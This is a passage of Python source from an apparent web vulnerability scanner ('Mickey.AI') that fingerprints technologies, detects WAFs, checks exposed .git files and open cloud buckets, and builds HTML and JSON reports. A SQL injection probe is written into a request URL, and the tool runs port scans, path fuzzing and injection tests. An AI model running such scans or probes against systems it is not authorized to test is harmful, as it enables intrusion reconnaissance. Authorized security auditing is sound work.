    if "php" in x_powered.lower():
        m = re.search(r'PHP/(\d+\.\d+(?:\.\d+)?)', x_powered)
        tech["Backend"] = f"PHP {m.group(1) if m else ''}".strip()
    elif "asp.net" in x_powered.lower():
        tech["Backend"] = "ASP.NET"

    cookies = str(headers.get("Set-Cookie", ""))
    if "PHPSESSID" in cookies: tech["Backend"] = tech.get("Backend", "") + " PHP"
    if "laravel_session" in cookies: tech["Framework"] = "Laravel"
    if "JSESSIONID" in cookies: tech["Backend"] = "Java / Spring"
    if "csrftoken" in cookies: tech["Framework"] = "Django"

    cms_patterns = {"WordPress": [r"wp-content", r"wp-includes"], "Joomla": [r"com_content", r"joomla"],
                    "Drupal": [r"drupal.js", r"Drupal.settings"], "Magento": [r"mage/"], "Shopify": [r"shopify"]}
    for cms, pats in cms_patterns.items():
        for p in pats:
            if re.search(p, body, re.IGNORECASE):
                tech["CMS"] = cms
                break

    js_patterns = {"React": [r"react\.js", r"__REACT_DEVTOOLS"], "Vue.js": [r"vue\.js", r"__VUE_DEVTOOLS"],
                   "Angular": [r"angular\.js", r"ng-"], "jQuery": [r"jquery"],
                   "Bootstrap": [r"bootstrap\.", r"bootstrap"], "Next.js": [r"__NEXT_DATA__"]}
    for lib, pats in js_patterns.items():
        for p in pats:
            if re.search(p, body, re.IGNORECASE):
                tech["Frontend Library"] = lib
                break

    if headers.get("CF-RAY", ""): tech["CDN/Proxy"] = "Cloudflare"
    via = headers.get("Via", "")
    if "akamai" in via.lower(): tech["CDN/Proxy"] = "Akamai"
    if "fastly" in via.lower(): tech["CDN/Proxy"] = "Fastly"

    return tech


def detect_waf(url: str, rate_limiter: RateLimiter = None) -> List[Dict]:
    findings = []
    benign = make_request(url, timeout=4.0, rate_limiter=rate_limiter)
    malicious = make_request(url + "?id=1' OR '1'='1", timeout=4.0, rate_limiter=rate_limiter)
    if benign["status"] and malicious["status"]:
        headers = malicious["headers"]
        waf_indicators = {"Cloudflare": ["cf-ray", "__cfduid"], "AWS WAF": ["x-amzn-requestid"],
                          "Akamai": ["x-akamai-"], "F5 BIG-IP": ["big-ip"], "Imperva": ["incapsula"],
                          "Sucuri": ["sucuri"], "ModSecurity": ["mod_security"]}
        detected = []
        for waf, inds in waf_indicators.items():
            if any(i in str(headers).lower() for i in inds):
                detected.append(waf)
        if malicious["status"] in (403, 406, 429, 503) and malicious["status"] != benign["status"]:
            findings.append({"severity": "INFO", "type": "WAF", "id": "waf_detected",
                             "url": url, "detail": f"Active Web Application Firewall detected: {', '.join(detected) or 'Generic WAF Filter'}"})
        elif detected:
            findings.append({"severity": "INFO", "type": "WAF", "id": "waf_headers",
                             "url": url, "detail": f"WAF signatures present in response headers: {', '.join(detected)}"})
    return findings


def check_git_exposure(base_url: str, rate_limiter: RateLimiter = None) -> List[Dict]:
    findings = []
    for path in ["/.git/config", "/.git/HEAD", "/.gitignore"]:
        url = base_url.rstrip("/") + path
        resp = make_request(url, timeout=4.0, rate_limiter=rate_limiter)
        if resp["status"] == 200:
            if "[core]" in resp["text"] or "ref:" in resp["text"]:
                findings.append({"severity": "CRITICAL", "type": "Git Exposure", "id": "git_leak",
                                 "url": url, "detail": f"Publicly accessible Git repository file identified at {path}"})
    return findings


def check_cloud_buckets(domain: str) -> List[Dict]:
    findings = []
    base = domain.replace(".", "-").replace("www-", "").split("-")[0]
    patterns = [f"{domain}", f"{domain}-assets", f"{domain}-backup", f"{base}-assets"]
    urls = []
    for pat in patterns[:4]:
        urls.append(f"https://{pat}.s3.amazonaws.com/")
        urls.append(f"https://storage.googleapis.com/{pat}/")

    def check_bucket(url):
        resp = make_request(url, timeout=4.0)
        if resp["status"] in (200, 301, 403):
            if "ListBucketResult" in resp["text"] or "Contents" in resp["text"]:
                return {"severity": "HIGH", "type": "Cloud Storage Exposure", "id": "cloud_bucket",
                        "url": url, "detail": "Cloud storage bucket is publicly listable without authentication"}
        return None

    with concurrent.futures.ThreadPoolExecutor(max_workers=8) as ex:
        futures = [ex.submit(check_bucket, u) for u in urls]
        for f in concurrent.futures.as_completed(futures):
            res = f.result()
            if res:
                findings.append(res)
    return findings


class ReportGenerator:
    def __init__(self, domain: str, output_dir: str):
        self.domain = domain
        self.output_dir = output_dir
        os.makedirs(self.output_dir, exist_ok=True)

    def json_report(self, results: dict) -> str:
        path = os.path.join(self.output_dir, "scan_report.json")
        with open(path, "w", encoding="utf-8") as f:
            json.dump(results, f, indent=2, default=str)
        return path

    def html_report(self, results: dict) -> str:
        sev_color = {"CRITICAL": "#ef4444", "HIGH": "#f97316", "MEDIUM": "#eab308", "LOW": "#22c55e", "INFO": "#06b6d4"}
        prio_color = {"P1 - Critical Urgent": "#dc2626", "P1 - Critical": "#dc2626", "P2 - High": "#ea580c", "P3 - Medium": "#d97706", "P4 - Low / Hardening": "#0284c7"}
        
        html_parts = [f'''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Mickey.AI SOC Security Advisory Report - {html.escape(self.domain)}</title>
<style>
*{{margin:0;padding:0;box-sizing:border-box;}}
body{{font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif;background:#090d16;color:#e2e8f0;line-height:1.6;padding:24px;}}
.container{{max-width:1200px;margin:0 auto;}}
.header{{background:#111827;border:1px solid #1f2937;border-radius:14px;padding:28px;margin-bottom:24px;box-shadow:0 10px 25px -5px rgba(0,0,0,0.5);}}
.header h1{{color:#38bdf8;font-size:26px;margin-bottom:6px;display:flex;align-items:center;gap:10px;}}
.stats{{display:flex;gap:16px;margin-top:20px;flex-wrap:wrap;}}
.stat-card{{background:#1e293b;border:1px solid #334155;border-radius:8px;padding:14px 20px;min-width:110px;text-align:center;flex:1;}}
.stat-card .num{{font-size:24px;font-weight:bold;}}
.stat-card .label{{color:#94a3b8;font-size:11px;text-transform:uppercase;letter-spacing:0.05em;margin-top:4px;}}
.section{{background:#111827;border:1px solid #1f2937;border-radius:12px;padding:22px;margin-bottom:24px;box-shadow:0 4px 6px -1px rgba(0,0,0,0.2);}}
.section h2{{color:#38bdf8;margin-bottom:16px;font-size:18px;display:flex;align-items:center;gap:8px;}}
.card-finding{{background:#0f172a;border:1px solid #1e293b;border-radius:10px;padding:18px;margin-bottom:16px;}}
.badge{{display:inline-block;padding:3px 10px;border-radius:6px;font-size:11px;font-weight:700;color:#fff;}}
.badge-prio{{display:inline-block;padding:2px 8px;border-radius:4px;font-size:10px;font-weight:600;background:#1e293b;color:#38bdf8;border:1px solid #334155;}}
.chip{{display:inline-block;background:#1e293b;border:1px solid #334155;border-radius:6px;padding:4px 10px;margin:3px;font-size:12px;color:#cbd5e1;}}
.advisory-box{{display:grid;grid-template-columns:1fr 1fr;gap:14px;margin-top:14px;background:#090d16;border:1px solid #1e293b;border-radius:8px;padding:14px;}}
@media (max-width: 800px) {{ .advisory-box {{ grid-template-columns: 1fr; }} }}
.adv-col h4{{font-size:12px;text-transform:uppercase;letter-spacing:0.05em;margin-bottom:8px;display:flex;align-items:center;gap:6px;}}
.threat-col h4{{color:#f87171;}}
.defense-col h4{{color:#34d399;}}
.adv-text{{font-size:12px;color:#cbd5e1;white-space:pre-line;line-height:1.5;}}
.soc-box{{margin-top:10px;background:#1e293b;border-left:3px solid #38bdf8;padding:8px 12px;border-radius:0 6px 6px 0;font-size:11px;color:#94a3b8;}}
table{{width:100%;border-collapse:collapse;margin-top:8px;}}
th,td{{text-align:left;padding:10px 12px;border-bottom:1px solid #1f2937;font-size:13px;}}
th{{color:#94a3b8;font-size:11px;text-transform:uppercase;letter-spacing:0.05em;background:#0d131f;}}
tr:hover{{background:#1e293b;}}
.footer{{text-align:center;color:#64748b;font-size:12px;margin-top:40px;padding-top:20px;border-top:1px solid #1e293b;}}
</style>
</head>
<body>
<div class="container">
<div class="header">
<h1>🛡️ Mickey.AI SOC Security Advisory & Penetration Audit Report</h1>
<p style="color:#94a3b8;font-size:14px;">Target Domain: <strong style="color:#f8fafc;">{html.escape(self.domain)}</strong> (IP: {results.get('ip', 'N/A')})</p>
<p style="color:#64748b;font-size:12px;margin-top:2px;">Audit Timestamp: {results.get('timestamp', '')} | Duration: {results.get('duration_seconds', 0)}s</p>
<div class="stats">
<div class="stat-card"><div class="num" style="color:#ef4444;">{results.get('critical_count',0)}</div><div class="label">Critical</div></div>
<div class="stat-card"><div class="num" style="color:#f97316;">{results.get('high_count',0)}</div><div class="label">High</div></div>
<div class="stat-card"><div class="num" style="color:#eab308;">{results.get('medium_count',0)}</div><div class="label">Medium</div></div>
<div class="stat-card"><div class="num" style="color:#22c55e;">{results.get('low_count',0)}</div><div class="label">Low</div></div>
<div class="stat-card"><div class="num" style="color:#06b6d4;">{results.get('info_count',0)}</div><div class="label">Info</div></div>
</div>
</div>''']

        findings = results.get("findings", [])
        if findings:
            html_parts.append('<div class="section"><h2>🚨 Identified Vulnerabilities & SOC Threat Analysis</h2>')
            order = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3, "INFO": 4}
            for f in sorted(findings, key=lambda x: order.get(x.get("severity","INFO"), 9)):
                sev = f.get("severity","INFO")
                color = sev_color.get(sev, "#06b6d4")
                vuln_type = html.escape(f.get("type","Unknown"))
                detail = html.escape(f.get("detail",""))
                url = html.escape(f.get("url",""))
                cwe = html.escape(f.get("cwe", "CWE-General"))
                owasp = html.escape(f.get("owasp", "A05:2021-Security Misconfiguration"))
                prio = html.escape(f.get("soc_priority", "P3 - Medium"))
                prio_bg = prio_color.get(prio, "#334155")
                attacks = html.escape(f.get("attack_vectors", "No specific threat model documented."))
                prevention = html.escape(f.get("prevention", "Follow standard OWASP mitigation guidelines."))
                soc_rec = html.escape(f.get("soc_recommendation", "Review component configuration and monitor access logs."))

                url_html = f'<div style="font-size:11px;color:#38bdf8;margin-top:6px;font-family:monospace;word-break:break-all;"><strong>Target URL:</strong> {url}</div>' if url else ""

                html_parts.append(f'''
<div class="card-finding" style="border-left: 4px solid {color};">
  <div style="display:flex;justify-content:space-between;align-items:flex-start;flex-wrap:wrap;gap:8px;margin-bottom:8px;">
    <div>
      <span class="badge" style="background:{color};">{sev}</span>
      <span class="badge-prio" style="border-color:{prio_bg};color:{prio_bg};margin-left:6px;">{prio}</span>
      <strong style="font-size:15px;color:#f8fafc;margin-left:8px;">{vuln_type}</strong>
    </div>
    <div style="font-size:11px;color:#94a3b8;">
      <span class="chip" style="margin:0;">{owasp}</span>
      <span class="chip" style="margin:0;">{cwe.split(':')[0]}</span>
    </div>
  </div>

  <p style="color:#e2e8f0;font-size:13px;margin-top:4px;">{detail}</p>
  {url_html}

  <div class="advisory-box">
    <div class="adv-col threat-col">
      <h4>⚔️ Potential Attack Vectors & Exploitation</h4>
      <div class="adv-text">{attacks}</div>
    </div>
    <div class="adv-col defense-col">
      <h4>🛡️ How to Prevent & Remediate</h4>
      <div class="adv-text">{prevention}</div>
    </div>
  </div>

  <div class="soc-box">
    <strong>📋 SOC Analyst Recommendation:</strong> {soc_rec}
  </div>
</div>
''')
            html_parts.append('</div>')

        tech_stack = results.get("tech_stack", {})
        if tech_stack:
            html_parts.append('<div class="section"><h2>🛠️ Technology Fingerprint & Infrastructure</h2><div style="margin-top:6px;">')
            for cat, val in tech_stack.items():
                html_parts.append(f'<span class="chip"><strong>{html.escape(cat)}:</strong> {html.escape(val)}</span>')
            html_parts.append('</div></div>')

        subdomains = results.get("subdomains", [])
        if subdomains:
            html_parts.append('<div class="section"><h2>🌐 Discovered Subdomains</h2><table><tr><th>Subdomain</th><th>Resolved IP</th></tr>')
            for sub, ip in sorted(subdomains, key=lambda x: x[0]):
                html_parts.append(f'<tr><td>{html.escape(sub)}</td><td style="font-family:monospace;color:#94a3b8;">{html.escape(ip)}</td></tr>')
            html_parts.append('</table></div>')

        ports = results.get("open_ports", [])
        if ports:
            html_parts.append('<div class="section"><h2>🔌 Open Ports & Network Services</h2><table><tr><th>Port</th><th>Service</th><th>Service Banner / Response</th></tr>')
            for port, service, banner in ports:
                html_parts.append(f'<tr><td style="font-weight:bold;color:#38bdf8;">{port}/tcp</td><td>{html.escape(str(service))}</td><td style="font-size:12px;color:#94a3b8;font-family:monospace;">{html.escape(str(banner[:80]))}</td></tr>')
            html_parts.append('</table></div>')

        paths = results.get("discovered_paths", [])
        if paths:
            html_parts.append('<div class="section"><h2>📁 Discovered Endpoints & Attack Surface</h2><table><tr><th style="width:80px;">Status</th><th>Endpoint URL</th><th>Response Size</th></tr>')
            for code, length, url, extra in sorted(paths, key=lambda x: x[0]):
                html_parts.append(f'<tr><td><span class="badge" style="background:#334155;">{code}</span></td><td style="font-family:monospace;font-size:12px;">{html.escape(url)}</td><td>{length} bytes</td></tr>')
            html_parts.append('</table></div>')

        html_parts.append(f'<div class="footer"><p>Generated by Mickey.AI Advanced SOC Vulnerability Scanner</p><p>For authorized defensive auditing and incident prevention.</p></div></div></body></html>')
        path = os.path.join(self.output_dir, "scan_report.html")
        with open(path, "w", encoding="utf-8") as f:
            f.write("\n".join(html_parts))
        return path


class WebScannerRunner:
    """
    High-performance scanner runner with asynchronous event streaming.
    """
    def __init__(self, scan_id: str, domain: str, threads: int = 25,
                 full_scan: bool = False, stealth: bool = False,
                 output_dir: str = None, event_callback: Optional[Callable] = None):
        self.scan_id = scan_id
        self.domain = domain.lower().strip()
        self.threads = max(10, min(threads, 60))
        self.full_scan = full_scan
        self.stealth = stealth
        self.output_dir = output_dir or os.path.abspath(f"reports/{scan_id}")
        self.event_cb = event_callback or (lambda evt, data: None)
        self.rate_limiter = RateLimiter(rate=5.0 if stealth else 30.0, burst=15 if stealth else 60)
        self.results = {
            "scan_id": scan_id,
            "domain": self.domain,
            "timestamp": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            "status": "running",
            "progress": 0,
            "current_phase": "Initializing",
            "subdomains": [],
            "open_ports": [],
            "tech_stack": {},
            "findings": [],
            "discovered_paths": [],
            "dns_records": {},
            "logs": [],
        }

    def emit_log(self, message: str, level: str = "info"):
        log_entry = {
            "time": datetime.now().strftime("%H:%M:%S"),
            "message": message,
            "level": level
        }
        self.results["logs"].append(log_entry)
        self.event_cb("log", log_entry)

    def set_progress(self, percentage: int, phase_name: str):
        self.results["progress"] = percentage
        self.results["current_phase"] = phase_name
        self.event_cb("progress", {"progress": percentage, "phase": phase_name})

    def run(self) -> dict:
        start_time = datetime.now()
        self.emit_log(f"Starting Mickey.AI vulnerability audit for: {self.domain}", "info")
        self.set_progress(5, "Target Resolution")

        # 0. Resolve target DNS
        try:
            ip = socket.gethostbyname(self.domain)
            self.results["ip"] = ip
            self.emit_log(f"Target successfully resolved: {self.domain} → {ip}", "success")
        except socket.gaierror:
            self.emit_log(f"Failed to resolve domain DNS for: {self.domain}", "error")
            self.results["status"] = "failed"
            self.event_cb("failed", {"error": "Domain DNS resolution failed"})
            return self.results

        # 1. Phase 1: Subdomain Enumeration (Parallelized OSINT + DNS)
        self.set_progress(15, "Subdomain Enumeration")
        self.emit_log("Phase 1: Querying certificate transparency logs & DNS records in parallel...", "info")
        sub_enum = SubdomainEnumerator(self.domain, self.threads, self.rate_limiter, self.emit_log)
        subdomains = sub_enum.enumerate(f"https://{self.domain}/")
        self.results["subdomains"] = [(s, ip) for s, ip in subdomains]
        self.event_cb("subdomains_updated", {"subdomains": self.results["subdomains"]})

        # 2. Phase 2: High-Speed Port & Service Discovery
        self.set_progress(35, "Port & Service Discovery")
        self.emit_log(f"Phase 2: High-speed TCP socket probing on host {ip}...", "info")
        scanner = PortScanner(ip, self.threads, self.full_scan, self.emit_log)
        ports = scanner.scan()
        self.results["open_ports"] = ports
        self.event_cb("ports_updated", {"open_ports": ports})

        # 3. Phase 3 & 4: Web Checks
        base_urls = [f"https://{self.domain}", f"http://{self.domain}"]

        # Phase 3: SSL/TLS & Security Headers
        self.set_progress(50, "SSL/TLS & Security Headers Analysis")
        self.emit_log("Phase 3: Inspecting cryptographic protocols and HTTP security headers...", "info")
        working_url = None
        for base_url in base_urls:
            resp = make_request(base_url, timeout=4.0, rate_limiter=self.rate_limiter)
            if resp["status"]:
                working_url = base_url
                header_findings = check_security_headers(resp)
                self.results["findings"].extend(header_findings)
                if base_url.startswith("https"):
                    ssl_findings = sslyze_analysis(self.domain)
                    self.results["findings"].extend(ssl_findings)
                break

        primary_url = working_url or f"http://{self.domain}"

        # Phase 4: Endpoint Fuzzing
        self.set_progress(65, "Endpoint & Directory Discovery")
        self.emit_log("Phase 4: Scanning for common administrative endpoints and configuration exposures...", "info")
        paths = path_fuzzer(primary_url, threads=self.threads, rate_limiter=self.rate_limiter, log_cb=self.emit_log)
        self.results["discovered_paths"].extend(paths)
        self.event_cb("paths_updated", {"paths": self.results["discovered_paths"]})

        # Phase 5: Web Vulnerability Detection Engine
        self.set_progress(80, "Web Vulnerability Verification")
        self.emit_log("Phase 5: Concurrently testing for injection weaknesses (SQLi, XSS, Command Injection, LFI, SSRF)...", "info")
        vuln_engine = WebVulnEngine(primary_url, self.rate_limiter, self.emit_log)
        vuln_findings = vuln_engine.run_all(discovered_endpoints=paths, threads=self.threads)
        self.results["findings"].extend(vuln_findings)
        self.results["findings"].extend(check_open_redirect(primary_url, self.rate_limiter))

        # Phase 6: Technology Stack & Fingerprinting
        self.set_progress(88, "Technology Fingerprinting")
        self.emit_log("Phase 6: Analyzing response signatures and framework fingerprints...", "info")
        self.results["tech_stack"] = advanced_tech_fingerprinting(primary_url, self.rate_limiter)
        self.event_cb("tech_updated", {"tech_stack": self.results["tech_stack"]})

        # WAF and Git Exposure
        self.results["findings"].extend(detect_waf(primary_url, self.rate_limiter))
        self.results["findings"].extend(check_git_exposure(primary_url, self.rate_limiter))

        # Phase 7: Cloud & DNS Records
        self.set_progress(95, "Cloud Storage & DNS Records Audit")
        self.emit_log("Phase 7: Auditing public cloud storage buckets, DNS posture, and email security...", "info")
        self.results["findings"].extend(check_cloud_buckets(self.domain))
        self.results["findings"].extend(check_email_dns_security(self.domain))
        self.results["dns_records"] = sub_enum.from_dns_records()

        # Enrich all findings with SOC Threat Advisories & Prevention Guides
        self.results["findings"] = [enrich_finding(f) for f in self.results["findings"]]

        # Aggregate severity counts
        sev_counts = {"CRITICAL": 0, "HIGH": 0, "MEDIUM": 0, "LOW": 0, "INFO": 0}
        for f in self.results["findings"]:
            s = f.get("severity", "INFO")
            if s in sev_counts:
                sev_counts[s] += 1

        self.results.update({
            "critical_count": sev_counts["CRITICAL"],
            "high_count": sev_counts["HIGH"],
            "medium_count": sev_counts["MEDIUM"],
            "low_count": sev_counts["LOW"],
            "info_count": sev_counts["INFO"],
            "duration_seconds": round((datetime.now() - start_time).total_seconds(), 2),
            "status": "completed",
            "progress": 100,
            "current_phase": "Audit Complete"
        })

        # Generate Reports
        self.emit_log("Generating Mickey.AI JSON & HTML security audit reports...", "info")
        generator = ReportGenerator(self.domain, self.output_dir)
        json_path = generator.json_report(self.results)
        html_path = generator.html_report(self.results)
        self.results["json_report_path"] = json_path
        self.results["html_report_path"] = html_path

        self.set_progress(100, "Audit Complete — All 7 Phases Verified")
        self.emit_log(f"All phases complete in {self.results['duration_seconds']}s! Findings: {len(self.results['findings'])}", "success")
        self.event_cb("completed", self.results)
        return self.results
